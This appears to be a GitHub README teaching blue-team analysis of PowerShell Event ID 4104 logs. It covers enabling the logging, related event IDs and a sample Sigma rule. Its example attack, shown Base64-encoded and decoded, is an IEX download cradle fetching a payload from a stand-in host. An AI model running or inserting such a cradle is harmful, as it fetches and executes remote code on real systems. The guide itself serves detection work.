# powershell-forensics-4104
Self-taught security researcher from Turkey. Learned cybersecurity from AI while living with psychosis. PowerShell forensics, Windows logs, YAML security. Sharing knowledge. Dreaming of defending systems.

PowerShell Forensics: Event ID 4104
A comprehensive guide to PowerShell Script Block Logging (Event ID 4104) analysis for SOC analysts, blue team members, and security researchers.

📌 Why This Repository?
Attackers often hide their PowerShell commands using obfuscation techniques like Base64, hex encoding, or other methods. But here's the thing: PowerShell must de-obfuscate the code in memory before executing it.

That's where Event ID 4104 comes in. It captures the de-obfuscated, plain-text version of the script block — the actual malicious code.

This repository contains real-world examples, detection techniques, and analysis methods for PowerShell-based attacks.

🎯 What You'll Learn
What is Event ID 4104 and why it matters

Common PowerShell obfuscation techniques and how to detect them

Real attack examples with log analysis

How to enable Script Block Logging

Correlating 4104 with other Windows Event IDs

🔍 Real-World Example
Obfuscated command (Base64):

powershell
powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvAGMAYgBhAGQALgBjAG8AbQAvAHAAYQB5AGwAbwBhAGQAJwApAA==
What Event ID 4104 shows (de-obfuscated):

powershell
IEX (New-Object Net.WebClient).DownloadString('http://cbad.com/payload')
Thanks to 4104, we can clearly see the attacker's intent — downloading and executing a malicious payload.

📊 Important Event IDs for PowerShell Forensics
Event ID	Description
4104	Script Block Logging (de-obfuscated code)
4103	Module logging (module activities)
4688	Process Creation (powershell.exe executed)
5156	Windows Filtering Platform connection
4624	Successful logon (if remote access)
⚙️ How to Enable Event ID 4104
Via Group Policy:
Run gpedit.msc

Navigate to: Computer Configuration > Administrative Templates > Windows Components > Windows PowerShell

Enable "Turn on Script Block Logging"

Optionally enable "Turn on PowerShell Script Block Logging" for script invocation

Via Registry:
reg
[HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging]
"EnableScriptBlockLogging"=dword:00000001
🧪 Sample Log Analysis
Here's what a 4104 log looks like in Windows Event Viewer:

text
Log Name: Microsoft-Windows-PowerShell/Operational
Event ID: 4104
Message:
Creating Scriptblock text (1 of 1):
IEX (New-Object Net.WebClient).DownloadString('http://cbad.com/payload')

ScriptBlock ID: 8f5a3b2c-1d4e-4f7a-9b3c-2d5e6f7a8b9c
Path: 
🛡️ Detection Rules
Example Sigma Rule:
yaml
title: PowerShell Download String via IEX
id: 12345678-1234-1234-1234-123456789012
status: experimental
description: Detects PowerShell downloading and executing payload
logsource:
  product: windows
  service: powershell
detection:
  selection:
    EventID: 4104
    ScriptBlockText|contains: 
      - 'DownloadString'
      - 'IEX'
      - 'Invoke-Expression'
  condition: selection
📁 Repository Structure
File/Folder	Description
README.md	This guide
examples/	Sample logs and analysis cases
scripts/	Helper scripts for log analysis
cheatsheet.md	Quick reference for Event IDs
sigma-rules/	Detection rules for SIEM
📚 Resources
Microsoft Docs: Script Block Logging

MITRE ATT&CK: T1059.001

PowerShell ♥ the Blue Team

👨‍💻 Contributing
This is an open-source project. Feel free to contribute by:

Adding new examples

Improving detection rules

Reporting issues

Sharing your own analysis

Just open a PR or create an issue.

📬 Contact
LinkedIn:https://www.linkedin.com/in/semih-sar%C4%B1-330858338/

GitHub: semihsari/powershell-forensics-4104

If you find this repository useful, please consider giving it a star. It helps others discover it too.

PowerShell can't hide. 4104 reveals everything. 🚀
